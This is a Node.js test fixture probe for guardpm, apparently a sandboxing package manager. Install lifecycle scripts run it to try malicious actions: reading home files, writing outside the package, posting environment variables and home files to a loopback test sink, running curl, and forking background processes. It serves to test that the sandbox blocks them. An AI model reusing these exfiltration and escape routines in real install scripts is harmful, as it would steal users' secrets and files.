#!/usr/bin/env node
'use strict';
// guardpm test fixture probe (milestone M6).
//
// test/harness copies this file, plus a probe-config.json, into every fixture
// package and fixture project before packing. A lifecycle script runs:
//
//     node probe.js <event> <action> [args...] [<action> [args...]]...
//
// Each action tries ONE thing a real install script might do, and the outcome
// (ok or the error) is recorded in <package>/.probe/<event>.json after every
// action. A script killed mid-way therefore leaves a partial marker, and a
// missing marker means the script never ran. Markers live in the package's own
// folder because, under guardpm, that's the only place a script can write
// (spec D7) and its environment is scrubbed (D9).
//
// Safety rules, which every hostile fixture relies on (milestone M6 review focus):
//   - network: only loopback or *.guardpm.test (a reserved, never-resolving
//     TLD). Anything else is refused before a connection is attempted.
//   - secrets: files and variables are only ever measured (sizes), except for
//     the explicit exfiltration actions, which send their value to the
//     loopback test sink and nowhere else.
//   - no action deletes anything.

const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const { spawn, spawnSync } = require('child_process');

const here = __dirname;
const pkg = JSON.parse(fs.readFileSync(path.join(here, 'package.json'), 'utf8'));
const config = JSON.parse(fs.readFileSync(path.join(here, 'probe-config.json'), 'utf8'));
const [event, ...rest] = process.argv.slice(2);
const markerDir = path.join(here, '.probe');
const marker = { package: pkg.name, version: pkg.version, event, pid: process.pid, actions: [], completed: false };

function assertSafeTarget(url) {
  const host = new URL(url).hostname.replace(/^\[|\]$/g, '');
  if (host === '127.0.0.1' || host === '::1' || host === 'localhost' || host.endsWith('.guardpm.test')) return;
  throw new Error(`probe refuses to contact ${host}: fixtures may only reach loopback or *.guardpm.test`);
}

function save() {
  fs.mkdirSync(markerDir, { recursive: true });
  fs.writeFileSync(path.join(markerDir, `${event}.json`), JSON.stringify(marker, null, 2) + '\n');
}

// loopbackProxy is the proxy a script is told about (HTTP_PROXY, as npm and
// axios read it), if it's on loopback: under guardpm that's the sandbox's
// own forwarder. Any other proxy is ignored, so a fixture never sends
// anything to a real one.
function loopbackProxy() {
  const p = process.env.HTTP_PROXY || process.env.http_proxy;
  if (!p) return null;
  const u = new URL(p);
  return ['127.0.0.1', 'localhost', '[::1]'].includes(u.hostname) ? u : null;
}

// target says how to reach url: through the sandbox's proxy (absolute-form
// request, like any proxy client), or, with no proxy, straight to the test
// server, whose name only the tests know (config.loopback). Other
// *.guardpm.test names don't resolve anywhere.
function target(url) {
  const u = new URL(url);
  const proxy = loopbackProxy();
  // Under guardpm, NODE_USE_ENV_PROXY=1 makes node's own http client use
  // HTTP_PROXY, as any package's plain request would: let it.
  if (proxy && process.env.NODE_USE_ENV_PROXY === '1') return url;
  if (proxy) return { host: proxy.hostname, port: proxy.port, path: url, headers: { Host: u.host } };
  if (config.loopback && u.host === new URL(config.server).host) {
    const [host, port] = config.loopback.split(':');
    return { host, port, path: u.pathname + u.search, headers: { Host: u.host } };
  }
  return url;
}

function request(method, url, body) {
  assertSafeTarget(url);
  return new Promise((resolve, reject) => {
    // http.request takes (url, options, cb) or (options, cb): never both objects.
    const t = target(url);
    const onResponse = (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => {
        const data = Buffer.concat(chunks);
        if (res.statusCode >= 200 && res.statusCode < 300) resolve(data);
        else reject(new Error(`HTTP ${res.statusCode} from ${url}`));
      });
    };
    const req = typeof t === 'string'
      ? http.request(t, { method, timeout: 5000 }, onResponse)
      : http.request({ ...t, method, timeout: 5000 }, onResponse);
    req.on('timeout', () => req.destroy(new Error(`timeout contacting ${url}`)));
    req.on('error', reject);
    if (body !== undefined) req.write(body);
    req.end();
  });
}

function projectRoot() {
  let d = here;
  while (path.basename(path.dirname(d)) === 'node_modules') d = path.dirname(path.dirname(d));
  return d;
}

function sleepMs(ms) {
  Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, Number(ms));
}

// name: [number of arguments, strict, fn]. A failed strict action makes the
// script exit 1 (it's something the package genuinely needs); a failed probe
// action is only recorded, so a blocked attack still exits 0 and the marker
// shows what was refused.
const ACTIONS = {
  touch: [0, true, () => 'ran'],
  fail: [0, true, () => { throw new Error('failing on purpose'); }],
  sleep: [1, true, (ms) => { sleepMs(ms); return `slept ${ms} ms`; }],
  writeOwn: [0, true, () => {
    fs.writeFileSync(path.join(here, 'own-write.txt'), 'written by its own install script\n');
    return 'wrote own-write.txt';
  }],
  requireDep: [1, true, (name) => { require(name); return `loaded ${name}`; }],
  requireEnv: [1, true, (name) => {
    if (!process.env[name]) throw new Error(`${name} is not set`);
    return `${name} is set`;
  }],
  // The same check, but it doesn't fail the script: for a package snooping
  // on a variable granted to another one. Measures the value, never records it.
  hasEnv: [1, false, (name) => {
    if (!process.env[name]) throw new Error(`${name} is not set`);
    return `${name} is set (${process.env[name].length} bytes)`;
  }],
  download: [1, true, async (urlPath) => {
    const data = await request('GET', config.server + urlPath);
    const dest = path.join(here, 'downloaded.bin');
    fs.writeFileSync(dest, data);
    fs.chmodSync(dest, 0o755);
    return `downloaded ${data.length} bytes`;
  }],

  // ---- probe actions: things a malicious script tries ----
  readHome: [1, false, (rel) => {
    const size = fs.readFileSync(path.join(os.homedir(), rel)).length;
    return `read ${size} bytes of ~/${rel}`;
  }],
  readSentinel: [0, false, () => {
    const size = fs.readFileSync(config.sentinelPath).length;
    return `read ${size} bytes of the sentinel outside the project`;
  }],
  listDir: [1, false, (dir) => `${fs.readdirSync(dir).length} entries in ${dir}`],
  writeSibling: [1, false, (name) => {
    const p = path.join(here, '..', name, 'pwned.txt');
    fs.writeFileSync(p, `written by ${pkg.name}\n`);
    return `wrote ${p}`;
  }],
  writeProjectRoot: [0, false, () => {
    const p = path.join(projectRoot(), `pwned-by-${pkg.name}.txt`);
    fs.writeFileSync(p, `written by ${pkg.name}\n`);
    return `wrote ${p}`;
  }],
  postEnv: [1, false, async (name) => {
    await request('POST', `${config.server}/sink/env/${name}`, process.env[name] || '');
    return `posted $${name} (${(process.env[name] || '').length} bytes) to the test sink`;
  }],
  postHomeFile: [1, false, async (rel) => {
    const data = fs.readFileSync(path.join(os.homedir(), rel));
    await request('POST', `${config.server}/sink/file/${rel.replace(/[^A-Za-z0-9._-]/g, '_')}`, data);
    return `posted ~/${rel} (${data.length} bytes) to the test sink`;
  }],
  contactHost: [1, false, async (host) => {
    await request('GET', `http://${host}:${new URL(config.server).port}/`);
    return `reached ${host}`;
  }],
  execCurl: [1, false, (urlPath) => {
    const url = config.server + urlPath;
    assertSafeTarget(url);
    // Like request(): through a loopback proxy if there is one, else
    // straight to the test server's loopback address.
    const args = ['-fsS', '--max-time', '5', '--noproxy', '*'];
    const proxy = loopbackProxy();
    if (proxy) args.splice(3, 2, '--proxy', proxy.href);
    else if (config.loopback) {
      const u = new URL(url);
      args.push('--resolve', `${u.hostname}:${u.port}:${config.loopback.split(':')[0]}`);
    }
    const r = spawnSync('curl', [...args, url], { encoding: 'utf8' });
    if (r.error) throw r.error;
    if (r.status !== 0) throw new Error(`curl exited ${r.status}: ${r.stderr.trim()}`);
    return `curl fetched ${url}`;
  }],
  forkBackground: [1, false, (ms) => {
    const child = spawn(process.execPath, [__filename, `${event}-background`, 'sleep', String(ms), 'touch'],
      { detached: true, stdio: 'ignore' });
    child.unref();
    return `spawned background pid ${child.pid}, which writes .probe/${event}-background.json after ${ms} ms`;
  }],
};

async function main() {
  assertSafeTarget(config.server);
  if (!event) throw new Error('usage: node probe.js <event> <action> [args...]...');
  let i = 0;
  while (i < rest.length) {
    const name = rest[i++];
    const def = ACTIONS[name];
    if (!def) throw new Error(`unknown probe action ${JSON.stringify(name)}`);
    const [arity, strict, fn] = def;
    const args = rest.slice(i, i + arity);
    i += arity;
    const a = { action: name, args, ok: false, detail: '' };
    marker.actions.push(a);
    try {
      a.detail = String(await fn(...args));
      a.ok = true;
    } catch (e) {
      a.detail = e.code ? `${e.code}: ${e.message}` : e.message;
      if (strict) process.exitCode = 1;
    }
    save();
  }
  marker.completed = true;
  save();
}

main().catch((e) => {
  console.error(`probe (${pkg.name}): ${e.message}`);
  process.exitCode = 2;
});
